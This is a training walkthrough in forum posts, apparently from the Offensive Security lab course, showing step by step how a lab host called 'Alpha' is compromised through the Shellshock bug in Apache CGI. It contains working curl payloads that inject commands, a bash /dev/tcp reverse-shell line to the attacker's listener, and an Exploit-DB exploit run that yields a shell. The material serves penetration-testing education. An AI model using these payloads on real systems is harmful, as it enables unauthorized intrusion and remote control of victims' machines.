              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                             Reply       Reply With Quote



                05-19-2016,   11:25 AM                                                                                                       #12

                              g0tmi1k                                                                                     Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                          Posts:            462




              Information Gathering
              SearchSploit (Part 2)
              We know a few new things about the machine now - "phpMyAdmin" (not sure on the version), and Apache's mod_cgi is
              enabled and is working correctly.



              phpMyAdmin
              Unfortunately we don't have a version number. We could try to find some type of way to identify the version (e.g. is there
              "./readme.html", "./changelog.md", "./version.txt" or any version of these filenames and file extensions, else start making MD5
              hashes of pages and compare it to known versions...)
                 Code:
                  root@kali:~# searchsploit phpmyadmin | grep -v '/dos/' | wc -l
                  47
                  root@kali:~#




              So we can see there's a lot of "Cross Site Scripting" exploits for phpMyAdmin. This could a be possible attack vector, however we
              haven't seen any sign/clue of there being an external machine visiting the page. We also do not have any credentials to log into
              the web application (goes back to hoping brute forcing would work as the default passwords didn't). And without a version
              number, its going to be a long, boring process of trying them all out. If we need to, we can revisit this - so let's put it on the
              bottom of our "to try later" list.



              Apache CGI
              As we have found both "http://10.11.1.71/cgi-bin/admin.cgi" & "http://10.11.1.71/cgi-bin/test.cgi", let's search to see if
              theres any public exploits (unfortunately we don't have a version number):

                 Code:
                  root@kali:~# searchsploit apache cgi | grep -v '/dos/'
                  ...




5 of 32                                                                                                                                      5/10/17, 9:55 AM

## Page 38

Offensive Security's Complete Guide to Alpha - Page 2                                https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Notice: We could have had a slight more striker search term of 'mod_cgi' as that's what we really are targeting.



              So filtering out these results (based on version numbers that do not match), only 1 exploit matches (as its missing a version
              number!):


                   Apache mod_cgi - Remote Exploit (Shellshock)


              Notice how we have seen "Apache + PHP 5.x (< 5.3.12 & < 5.4.2) - cgi-bin Remote Code Execution Exploit" twice now
              (however the PHP version is too low), as well as the tag of "(Shellshock)" in a exploit tile: "PHP 5.x (< 5.6.2) - Bypass
              disable_functions (Shellshock Exploit)". This could all be promising...



              Summary
              This "Shellshock" vulnerability and exploit has gone to the top of our "to try list". It would be wise now to start looking up and
              researching what shellshock is. If it doesn't work out, we can fall back to our PHP exploits.
              We have gathered a lot of information about the target now, there are no more "obvious" paths. If we wanted to start to find
              more, we could use a different wordlist to brute force, or use a "web scanner" (such as "nikto") to really start poking hard at
              the system.
              We have followed on the basic paths and kept on going on the trail till what appears to be the end.
              Last edited by g0tmi1k; 08-15-2016 at 10:18 AM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                               Reply       Reply With Quote



                05-19-2016,   12:16 PM                                                                                                         #13

                              g0tmi1k                                                                                       Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                            Posts:            462




              Information Gathering
              ShellShock
              For some background reading on shellshock, see here.
              ...and linking back around to the IRC bot hint, could this be what it was referencing?



              Web Scanners
              We have managed to get this far, without using any exploits or vulnerability. We simply just had our "end user" hat on and
              explored the system. The only poking we have done has been URL brute forcing and trying default/common passwords.
              This is going to change. This is when we start to attack the system (however, NOT trying to exploit it)



              Nmap
              Shellshock is so widespread, and well known it even got its own nmap script to check for it.
              Quickly checking the man page for the script (via the web page), we can understand how to use the script.

                 Code:
                  root@kali:~# ls -lah /usr/share/nmap/scripts/*shellshock*
                  -rw-r--r-- 1 root root 5.5K Mar 31 03:51 /usr/share/nmap/scripts/http-shellshock.nse
                  root@kali:~#
                  root@kali:~# nmap 10.11.1.71 -p 80 \




6 of 32                                                                                                                                        5/10/17, 9:55 AM

## Page 39

Offensive Security's Complete Guide to Alpha - Page 2                                https://forums.offensive-security.com/showthread.php?t=4689&page=2


                    --script=http-shellshock \
                    --script-args uri=/cgi-bin/test.cgi --script-args uri=/cgi-bin/admin.cgi


                  Starting Nmap 7.12 ( https://nmap.org ) at 2016-05-17 23:36 EDT
                  Nmap scan report for 10.11.1.71
                  Host is up (0.15s latency).
                  PORT    STATE SERVICE
                  80/tcp open http
                  | http-shellshock:
                  |    VULNERABLE:
                  |    HTTP Shellshock vulnerability
                  |      State: VULNERABLE (Exploitable)
                  |      IDs: CVE:CVE-2014-6271
                  |        This web application might be affected by the vulnerability known as Shellshock. It seems the server
                  |        is executing commands injected via malicious HTTP headers.
                  |
                  |      Disclosure date: 2014-09-24
                  |      References:
                  |        http://www.openwall.com/lists/oss-security/2014/09/24/10
                  |        https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
                  |        http://seclists.org/oss-sec/2014/q3/685
                  |_       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-7169
                  MAC Address: 00:50:56:89:54:66 (VMware)


                  Nmap done: 1 IP address (1 host up) scanned in 2.44 seconds
                  root@kali:~#




              Oooh! It's reported to be vulnerable     (bare in mind, it could be a false positive)
              Only problem is, we are not sure WHAT page (as we did feed in two different pages).
              It is simple enough to re-run the script with just one page at a time until we find out what page is vulnerable (or both?).
              However, instead, we can use "Nikto"...



              Nikto
              Nikto is a web scanner that checks for a wide number of known issues, and misconfigurations in a target. However, it performs a
              lot of request, but currently doesn't perform checks (or apply logic). As a result, you can expect a fair amount of false positives.
              This also takes a while to perform (in this case, over 20 minutes), so you may want to find a wise way to spend the time
              (cleaning up notes, screenshot-ing finding, making a drink/food, talking to colleague/loved ones or napping, or poking at
              another machine on the network).

                 Code:
                  root@kali:~# nikto -host 10.11.1.71
                  - Nikto v2.1.6
                  ---------------------------------------------------------------------------
                  + Target IP:          10.11.1.71
                  + Target Hostname:    10.11.1.71
                  + Target Port:        80
                  + Start Time:         2016-05-17 23:41:46 (GMT-4)
                  ---------------------------------------------------------------------------
                  + Server: Apache/2.4.7 (Ubuntu)
                  + Retrieved x-powered-by header: PHP/5.5.9-1ubuntu4.4
                  + The anti-clickjacking X-Frame-Options header is not present.
                  + The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
                  + The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different




7 of 32                                                                                                                                       5/10/17, 9:55 AM

## Page 40

Offensive Security's Complete Guide to Alpha - Page 2                                       https://forums.offensive-security.com/showthread.php?t=4689&page=2


                  + Root page / redirects to: site/index.php/
                  + Apache/2.4.7 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also cur
                  + OSVDB-112004: /cgi-bin/admin.cgi: Site appears vulnerable to the 'shellshock' vulnerability (http://cve.mitre.org/cgi-bin/cven
                  + OSVDB-112004: /cgi-bin/admin.cgi: Site appears vulnerable to the 'shellshock' vulnerability (http://cve.mitre.org/cgi-bin/cven
                  + Uncommon header 'x-ob_mode' found, with contents: 0
                  + OSVDB-3092: /cgi-bin/admin.cgi: This might be interesting...
                  + OSVDB-3092: /cgi-bin/test.cgi: This might be interesting...
                  + Server leaks inodes via ETags, header found with file /icons/README, fields: 0x13f4 0x438c034968a80
                  + OSVDB-3233: /icons/README: Apache default file found.
                  + OSVDB-3092: /license.txt: License file found may identify site software.
                  + /phpmyadmin/: phpMyAdmin directory found
                  + 8497 requests: 0 error(s) and 14 item(s) reported on remote host
                  + End Time:           2016-05-18 00:04:22 (GMT-4) (1356 seconds)
                  ---------------------------------------------------------------------------
                  + 1 host(s) tested
                  root@kali:~#




              This line is "interesting" to us (as it reenforces what nmap said about it being vulnerable, as well as saying what page -
              /cgi-bin/admin.cgi):


                  + OSVDB-112004: /cgi-bin/admin.cgi: Site appears vulnerable to the 'shellshock' vulnerability (http://cve.mitre.org/cgi-bin
                  /cvename...=CVE-2014-6278).


              ...and we also have gotten two CVEs (CVE-2014-6271 & CVE-2014-6278).



              Summary
              We have two different confirmations, from two different tools, that the target (Alpha) is vulnerable to the "ShellShock"
              vulnerability using the URL: http://10.11.1.71/cgi-bin/admin.cgi.



              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                          Reply        Reply With Quote



                05-19-2016,   01:01 PM                                                                                                                     #14

                              g0tmi1k                                                                                                   Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                                        Posts:            462




              Limited Shell
              We are now going to exploit the target in order to get a remote shell on it grating us command line access on the machine. We
              will use different exploits but all targeting the same vulnerability. We will do it "manually" (without the aid of an existing exploit,
              just a PoC), followed by using an pre-made exploit (from Exploit-DB), and lastly using the Metasploit framework.




8 of 32                                                                                                                                                    5/10/17, 9:55 AM

## Page 41

Offensive Security's Complete Guide to Alpha - Page 2                                      https://forums.offensive-security.com/showthread.php?t=4689&page=2


              Exploit #1 - Manually (Part 1 - PoC)
              Finding a PoC
              So we search for "Shellshock Poc", and the first hit gives us a Github page, which contains various "one liners" for each CVE (as
              theres multiple vulnerabilities for shellshock), which all "test" for the machine to see if it is vulnerable (we will need to alter it in
              a way to match our target in order to get a shell).




              First page, first hit .
              URL: https://github.com/mubix/shellshocker-pocs.




              PoC Code

                  CVE-2014-6271:
                  env X='() { :; }; echo "CVE-2014-6271 vulnerable"' bash -c id

                   CVE-2014-6278:
                   env X='() { _; } >_[$($())] { echo CVE-2014-6278 vulnerable; id; }' bash -c :
                   Additional information: http://lcamtuf.blogspot.com/2014/10/...y-cracked.html




9 of 32                                                                                                                                             5/10/17, 9:55 AM

## Page 42

Offensive Security's Complete Guide to Alpha - Page 2                            https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Standard Request
              Let's make a "normal" request to the target, and break down what's happening.

                 Code:
                  root@kali:~# curl -v http://10.11.1.71/cgi-bin/admin.cgi -s >/dev/null
                  *   Trying 10.11.1.71...
                  * Connected to 10.11.1.71 (10.11.1.71) port 80 (#0)
                  > GET /cgi-bin/admin.cgi HTTP/1.1
                  > Host: 10.11.1.71
                  > User-Agent: curl/7.47.0
                  > Accept: */*
                  >
                  < HTTP/1.1 200 OK
                  < Date: Thu, 19 May 2016 04:04:21 GMT
                  < Server: Apache/2.4.7 (Ubuntu)
                  < Vary: Accept-Encoding
                  < Transfer-Encoding: chunked
                  < Content-Type: text/html
                  <
                  { [367 bytes data]
                  * Connection #0 to host 10.11.1.71 left intact
                  root@kali:~#




10 of 32                                                                                                                          5/10/17, 9:55 AM

## Page 43

Offensive Security's Complete Guide to Alpha - Page 2                                          https://forums.offensive-security.com/showthread.php?t=4689&page=2




              So in the request:

                    The method (e.g. GET /cgi-bin/admin.cgi HTTP/1.1). This is required.
                    The hostname we are going to (e.g. Host: 10.11.1.71). Depending on how the web server is setup, this may be
                    required (Will it serve up the same page to a different domain? *cough* happens in the labs *cough*).
                    What made the request (e.g. User-Agent: curl/7.47.0). This is not required, but it is 'handy', in case the web master
                    wants to display a different version (e.g. mobile) for a different device.
                    What request is expected back (e.g. Accept: */*). This is not required.


              So we can try and inject our PoC into one of these fields or try to add a new value in (and hope it is processed - as it depends
              on how the web application and/or server is configured). A safe bet would be to try in either the user-agent or the accept fields
              as they are not essential in the request. As user-agents are often used a lot more, let's try this value first.




              PoC Request
              So let's overwrite the default user-agent in the request (which cURL automatically puts in):


                  PoC: '() { :; }; echo "CVE-2014-6271 vulnerable"' bash -c id
                  After: 'User-Agent: () { :; }; echo "CVE-2014-6271 vulnerable" bash -c id'



                 Code:
                  root@kali:~# curl -H 'User-Agent: () { :; }; echo "CVE-2014-6271 vulnerable" bash -c id' http://10.11.1.71/cgi-bin/admin.cgi
                  < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kernel
                  Memory Usage: 644/738MB (87.26%)
                  Disk Usage: 1/4GB (38%)
                  CPU Load: 0.00


                  Current users:


                  Filesystem      Size       Used Avail Use% Mounted on
                  /dev/sda1       4.8G       1.8G 2.9G 38% /
                  none            4.0K          0 4.0K    0% /sys/fs/cgroup
                  udev            359M       4.0K 359M    1% /dev
                  tmpfs            74M       484K   74M   1% /run
                  none            5.0M          0 5.0M    0% /run/lock
                  none            370M          0 370M    0% /run/shm
                  none            100M          0 100M    0% /run/user
                  < /pre>root@kali:~#
                  root@kali:~#




11 of 32                                                                                                                                        5/10/17, 9:55 AM

## Page 44

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Did you spot it? Let's do the diff trick from before and compare the web pages:

                 Code:
                  root@kali:~# curl http://10.11.1.71/cgi-bin/admin.cgi -s > before
                  root@kali:~#
                  root@kali:~# curl -H 'User-Agent: () { :; }; echo "CVE-2014-6271 vulnerable" bash -c id' http://10.11.1.71/cgi-bin/admin.cgi -s
                  root@kali:~#
                  root@kali:~# diff before after
                  1c1,2
                  < < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (ker
                  ---
                  > < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kern
                  > Memory Usage: 644/738MB (87.26%)
                  3c4
                  < CPU Load: 0.11
                  ---
                  > CPU Load: 0.10
                  root@kali:~#




              Woohoo! Alpha is vulnerable to shellshock! We have Remote Command Execution (RCE)                    .
              Now we can start enumeration the system in order to get a remote shell!



              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                           Reply       Reply With Quote



                05-19-2016,   02:24 PM                                                                                                     #15

                              g0tmi1k                                                                                  Join Date:     Jun 2011
                              Offsec Staff
                                                                                                                       Posts:             462




              Limited Shell
              Exploit #1 - Manually (Part 2 - Remote Shell)
              Let's see if we can tweak the PoC request in order to get the information we want to see from the target.
              We notice how the target is echo'ing out the part where we would want it to display the output of the "id" command. Under the




12 of 32                                                                                                                                   5/10/17, 9:55 AM

## Page 45

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2


              belief that adding ";" will break up the command, and chain the two separate commands together, we give it a go.

                 Code:
                  root@kali:~# curl -H 'User-Agent: () { :; }; echo "CVE-2014-6271 vulnerable"; bash -c id' http://10.11.1.71/cgi-bin/admin.cgi
                  < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kernel
                  < /pre>root@kali:~#
                  root@kali:~#




              Well, that stopped displaying the rest of the page, after where we injected!
              Note: If code execution last time was "okay", then this is "good" - but we know we can do "better"   .



              So rather than try and do two different commands in the request and chain them, let's execute one command that does lots of
              things.
              With a little bit of re-wording, we come up with the following (placing a command we want to execute between two markers):

                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; bash -c 'echo aaaa; uname -a; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi
                  < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kernel
                  root@kali:~#




              Urgh! It didn't work



              So let's try and debug why.
              Let's see about our shell environment:
                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; set" http://10.11.1.71/cgi-bin/admin.cgi
                  ...SNIP...< br>< /left>< br>HTTP_ACCEPT='*/*'
                  HTTP_HOST=10.11.1.71
                  HTTP_USER_AGENT ()
                  {
                      :
                  }
                  Memory Usage: 645/738MB (87.40%)
                  ...SNIP...
                  < /pre>root@kali:~#
                  root@kali:~#




              Ah! We haven't got a $PATH value. So we need to hardcode the full paths to any programs we want to call.




13 of 32                                                                                                                               5/10/17, 9:55 AM

## Page 46

Offensive Security's Complete Guide to Alpha - Page 2                                  https://forums.offensive-security.com/showthread.php?t=4689&page=2


                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; uname -a; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi
                  < left>< pre>Perl verion is 5.18.2< br>HTTP Server is Apache 2.4.7. Modules: < br>Operating System is Ubuntu Linux 14.04 (kernel
                  Linux alpha 3.13.0-32-generic #57-Ubuntu SMP Tue Jul 15 03:51:08 UTC 2014 x86_64 x86_64 x86_64 GNU/Linux
                  zzzz
                  < /pre>root@kali:~#
                  root@kali:~#




              And now we can see we executed the command "uname -a" in-between our two markers.



              The reason why we wanted to use markers, by using a bit of sed fu now, we can remove all unnecessary information on the
              page.

                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; uname -a; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi
                    | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'
                  Linux alpha 3.13.0-32-generic #57-Ubuntu SMP Tue Jul 15 03:51:08 UTC 2014 x86_64 x86_64 x86_64 GNU/Linux
                  root@kali:~#




              Bingo! Clean output of our command.
              If last time was "good", this is "better" .

              ...we can also assign a bash variable to the command, which we want to execute, making it even easier!

                 Code:
                  root@kali:~# cmd="id"
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; ${cmd}; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi -
                    | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'
                  uid=33(www-data) gid=33(www-data) groups=33(www-data)
                  root@kali:~#
                  root@kali:~# cmd="hostname -f"
                  root@kali:~# !curl
                  curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; ${cmd}; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi -s   | sed -n
                  alpha
                  root@kali:~#




              Notice this isn't "great" or "excellent". There is another stage or two - but its not required for this. You could go the extra mile
              by encoding the output of the command and then de-coding the output (via base64), incase any of the output "breaks" the
              exploit. The final stage would be to create a "fake" shell, by putting everything into a loop and waiting for input...



              Current Options
              So we have two options, either try to see if there's any tools pre-installed on the box, else see if we are able to upload a
              shell of our own and execute it (by generating something, such as msfvenom, or using what's in "/usr/share/webshells
              /perl/", as we know perl is on the box).
              Let's start by using the tools already on the box, just against itself. First thing to check is Netcat (which is why it's in the course
              materials).



              Netcat
              By using the "whereis" command, we can check to see if there is a match in the $PATH folders. This is used for programs to




14 of 32                                                                                                                                          5/10/17, 9:55 AM

## Page 47

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2


              be executed (so you can do "nc" rather than "/bin/nc")

                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; whereis nc; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.c
                    | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'
                  nc: /bin/nc /bin/nc.openbsd /usr/share/man/man1/nc.1.gz
                  root@kali:~#




              So there IS Netcat on the box, however it appears to be the OpenBSD version of Netcat (which is the only version that
              doesn't support "-e").
              There's multiple versions/forks of Netcat (such as GNU, OpenBSD, Traditional, Netcat6), and similar such as "ncat" - all of which
              offer different things.
              We can quickly check this by looking at the help screen:

                 Code:
                   root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; nc -h; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.cgi -
                    | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'
                  root@kali:~#




              That didn't work exactly as planned! There wasn't any output.
              This is because the output is using "stderr" (standard error) rather than "stdout" (standard output). (*cough* this is a very
              common issue we see with students *cough*).
              So by redirecting what would be shown via error's message, we should be able to see it.
              It's good practice to already redirect. If you are unsure what output is being used, try running the command locally and put
              ">/dev/null" at the end. If you see the output, then the error redirect may NOT be required.

                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; nc -h 2>&1; echo zzzz;'" http://10.11.1.71/cgi-bin/admin.c
                    | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'
                  OpenBSD netcat (Debian patchlevel 1.105-7ubuntu1)
                  This is nc from the netcat-openbsd package. An alternative nc is available
                  in the netcat-traditional package.
                  usage: nc [-46bCDdhjklnrStUuvZz] [-I length] [-i interval] [-O length]
                        [-P proxy_username] [-p source_port] [-q seconds] [-s source]
                        [-T toskeyword] [-V rtable] [-w timeout] [-X proxy_protocol]
                        [-x proxy_address[:port]] [destination] [port]
                      Command Summary:
                  ...SNIP...
                          -D        Enable the debug socket option
                          -d        Detach from stdin
                          -h        This help text
                  ...SNIP...
                  root@kali:~#




15 of 32                                                                                                                                    5/10/17, 9:55 AM

## Page 48

Offensive Security's Complete Guide to Alpha - Page 2                                         https://forums.offensive-security.com/showthread.php?t=4689&page=2




              We notice the following:

                   OpenBSD netcat (Debian patchlevel 1.105-7ubuntu1)
                   This is nc from the netcat-openbsd package. An alternative nc is available in the netcat-traditional package.


              ...and also the "-e" flag is not there (This is because this version of netcat is OpenBSD and doesn't come with it by default).

              Based on the output of "whereis" it appears that "netcat-traditional (/bin/nc.traditional)" is NOT installed on the target (can
              double check this by doing: "dpkg -l | grep netcat" and/or "find / -name 'nc.*' -type f") and it is only mentioned because it
              is known to be in the repository (which we can't install because we need Internet access on the machine AND to be root/sudo).

              That didn't work. However, we could try and use bash itself.
              Useful resource: Reverse Shell Cheat Sheet.
              Last edited by g0tmi1k; 07-22-2016 at 03:44 PM.




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                                           Reply   Reply With Quote



                05-22-2016,    08:47 AM                                                                                                                #16

                              g0tmi1k                                                                                              Join Date:     Jun 2011
                              Offsec Staff
                                                                                                                                   Posts:             462




              Limited Shell
              Exploit #1 - Manually (Part 3 - Bash Trick)
              Bash
              The first thing we are going to-do is setup our listener, which will be ready to catch the shell.
              Depending on the system or network configuration (there's a difference!), there may be a firewall in-place, performing egress
              filtering which is blocking out bound connections.
              We may need to discover what ports are allowed (either by trying "commonly" allowed values, or brute force), or encode our




16 of 32                                                                                                                                               5/10/17, 9:55 AM

## Page 49

Offensive Security's Complete Guide to Alpha - Page 2                                https://forums.offensive-security.com/showthread.php?t=4689&page=2


              traffic to look different to what is it (such as "http-tunnel"). *cough* You will need to-do something like this in the labs at
              some stage *cough*.

              We are going to use the default port for HTTPS "443" (however our traffic will be RAW - not SSL/TLS) - which is a commonly
              allowed port.

                 Code:
                  root@kali:~# nc -nlvp 443
                  Listening on [0.0.0.0] (family 0, port 443)




              Now we open a new terminal window, as the Netcat listener is waiting on a connection (tip, netcat only supports a single
              connection as it is single threaded. After a connection, you will need to restart it).
              We quickly check to see what our lab IP is:

                 Code:
                  root@kali:~# ip addr show dev tap0
                  3: tap0:
                   mtu 1500 qdisc pfifo_fast state UNKNOWN group default qlen 100
                      link/ether 8e:36:d0:72:cc:5a brd ff:ff:ff:ff:ff:ff
                      inet 10.11.0.4/16 brd 10.11.255.255 scope global tap0
                         valid_lft forever preferred_lft forever
                      inet6 fe80::8c36:d0ff:fe72:cc5a/64 scope link
                         valid_lft forever preferred_lft forever
                  root@kali:~#




              So our VPN IP is "10.11.0.4".



              Let's now try and create a connection (we didn't HAVE to put it in our command before, to keep it more "simple" as we don't
              care for any output from it, however it would make it harder to debug/troubleshot if something goes wrong).

                 Code:
                  root@kali:~# curl -H "User-Agent: () { :; }; /bin/bash -c 'echo aaaa; bash -i >& /dev/tcp/10.11.0.4/443 0>&1; echo zzzz;'" \
                    http://10.11.1.71/cgi-bin/admin.cgi -s | sed -n '/aaaa/{:a;n;/zzzz/b;p;ba}'




17 of 32                                                                                                                                        5/10/17, 9:55 AM

## Page 50

Offensive Security's Complete Guide to Alpha - Page 2                               https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Woohoo! Reverse shell          .
              Last edited by ipchain; 07-26-2016 at 12:30 AM. Reason: typo




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                              Reply       Reply With Quote



                05-22-2016,   09:11 AM                                                                                                        #17

                              g0tmi1k                                                                                      Join Date:    Jun 2011
                              Offsec Staff
                                                                                                                           Posts:            462




              Limited Shell
              Exploit #2 - Exploit-DB
              Remember when we looked up exploits using searchsploit, we saw one that was for "Apache mod_cgi" that we flagged to try
              later? Later is now .

                 Code:
                  root@kali:~# searchsploit Apache mod_cgi
                  ---------------------------------------------- ----------------------------------
                   Exploit Title                                | Path
                                                                | (/usr/share/exploitdb/platforms)
                  ---------------------------------------------- ----------------------------------
                  Apache mod_cgi - Remote Exploit (Shellshock) | ./linux/remote/34900.py
                  ---------------------------------------------- ----------------------------------
                  root@kali:~#




              First thing we are going to-do is copy it out of the path (as we may want to modify the exploit, leaving the original untouched in
              case we need it again another time. Plus it makes it easier to find the exploit!).
              Exploit: EDB-ID #34900: Apache mod_cgi - Remote Exploit (Shellshock)

                 Code:
                  root@kali:~# cp /usr/share/exploitdb/platforms/linux/remote/34900.py /root/alpha.py
                  root@kali:~#




18 of 32                                                                                                                                      5/10/17, 9:55 AM

## Page 51

Offensive Security's Complete Guide to Alpha - Page 2                                 https://forums.offensive-security.com/showthread.php?t=4689&page=2


                  root@kali:~# file /root/alpha.py
                  /root/alpha.py: a /usr/bin/env python script, ASCII text executable, with CRLF line terminators
                  root@kali:~#




              Before we run it, we quickly open it up in a text editor (we wouldn't want to blindly run something without checking it first,
              right?).
              You are able to use any cli tool (e.g. cat, less, vim, nano, emacs) or GUI (e.g. gedit, geany, atom).
              Things to keep an eye out for:
                    The very top of the file - Is there any text that needs to be commented out, which would prevent it from running?
                    Any malicious commands - Will it remove the any of our files? Call back home?
                    Comments from the author - Any information/tips of making it execute successfully? Any modifications needed to
                    support different environments?
                    How to execute it - do we need to use any command line arguments? Is there a help screen?


              In this case, its a straight forward python script, that will work out of the box, with a help screen. Everything looks to be in a
              working order.



              So let's now run it.

                 Code:
                  root@kali:~# python alpha.py




                             Shellshock apache mod_cgi remote exploit


                  Usage:
                  ./exploit.py var=< value>


                  Vars:
                  rhost: victim host
                  rport: victim port for TCP shell binding
                  lhost: attacker host for TCP shell reversing
                  lport: attacker port for TCP shell reversing
                  pages: specific cgi vulnerable pages (separated by comma)
                  proxy: host:port proxy


                  Payloads:
                  "reverse" (unix unversal) TCP reverse shell (Requires: rhost, lhost, lport)
                  "bind" (uses non-bsd netcat) TCP bind shell (Requires: rhost, rport)


                  Example:


                  ./exploit.py payload=reverse rhost=1.2.3.4 lhost=5.6.7.8 lport=1234
                  ./exploit.py payload=bind rhost=1.2.3.4 rport=1234




19 of 32                                                                                                                                           5/10/17, 9:55 AM

## Page 52

Offensive Security's Complete Guide to Alpha - Page 2                        https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Now it's just a case of filing in the information:
                 Code:
                  root@kali:~# python alpha.py \
                    payload=reverse rhost=10.11.1.71 lhost=10.11.0.4 lport=443 \
                    pages=/cgi-bin/test.cgi,/cgi-bin/admin.cgi
                  [!] Started reverse shell handler
                  [-] Trying exploit on : /cgi-bin/test.cgi
                  [-] Trying exploit on : /cgi-bin/admin.cgi
                  [!] Successfully exploited
                  [!] Incoming connection from 10.11.1.71
                  10.11.1.71>




              Woohoo! Reverse shell          .
              Last edited by ipchain; 07-26-2016 at 12:31 AM. Reason: typo




              PWB/OSCP (2011) | WiFu/OSWP (2013) | CTP/OSCE (2013) | AWAE (2015) | AWE (2016)



                                                                                                   Reply     Reply With Quote



                05-22-2016,   09:30 AM                                                                                           #18

                                                                                                              Join Date:    Jun 2011

                                                                                                              Posts:            462




20 of 32                                                                                                                         5/10/17, 9:55 AM

## Page 53

Offensive Security's Complete Guide to Alpha - Page 2                              https://forums.offensive-security.com/showthread.php?t=4689&page=2


                            g0tmi1k
                            Offsec Staff




              Limited Shell
              Exploit #3 - Metasploit
              Because we start up the Metasploit framework, let's bring up the PostgreSQL database which is what powers Metasploit's
              database.
              Reference: Kali Docs Metasploit Framework

                 Code:
                  root@kali:~# systemctl start postgresql
                  root@kali:~#
                  root@kali:~# systemctl status postgresql
                  ● postgresql.service - PostgreSQL RDBMS
                     Loaded: loaded (/lib/systemd/system/postgresql.service; disabled; vendor preset: disabled)
                     Active: active (exited) since Thu 2016-05-19 21:54:24 BST; 58s ago
                    Process: 4650 ExecStart=/bin/true (code=exited, status=0/SUCCESS)
                   Main PID: 4650 (code=exited, status=0/SUCCESS)


                  May 19 21:54:24 kali systemd[1]: Starting PostgreSQL RDBMS...
                  May 19 21:54:24 kali systemd[1]: Started PostgreSQL RDBMS.
                  May 19 21:55:15 kali systemd[1]: Started PostgreSQL RDBMS.
                  May 19 21:55:17 kali systemd[1]: Started PostgreSQL RDBMS.
                  root@kali:~#




              We then start up Metasploit service:
              Note, If this is your first time starting Metasploit framework, you may need to use "msfdb init" before running this command.

                 Code:
                  root@kali:~# msfdb start
                  root@kali:~#




              Now we can start up Metasploit console (and then check we are connected to the database):

                 Code:
                  root@kali:~# msfconsole -q
                  msf > db_status
                  [ *] postgresql connected to msf
                  msf >




21 of 32                                                                                                                                      5/10/17, 9:55 AM

## Page 54

Offensive Security's Complete Guide to Alpha - Page 2                             https://forums.offensive-security.com/showthread.php?t=4689&page=2




              Now just search for "shellshock" and see what options we have:
              Note, If this is your first time starting Metasploit framework, you may need to use "db_rebuild_cache" and wait about 5 minutes
              as you will see "[!] Module database cache not built yet, using slow search".

                 Code:
                  msf > search shellshock


                  Matching Modules
                  ================


                     Name                                                   Disclosure Date    Rank        Description
                     ----                                                   ---------------    ----        -----------
                     auxiliary/scanner/http/apache_mod_cgi_bash_env         2014-09-24         normal      Apache mod_cgi Bash Environment Variable Injec
                     auxiliary/server/dhclient_bash_env                     2014-09-24         normal      DHCP Client Bash Environment Variable Code Inj
                     exploit/linux/http/advantech_switch_bash_env_exec      2015-12-01         excellent   Advantech Switch Bash Environment Variable Cod
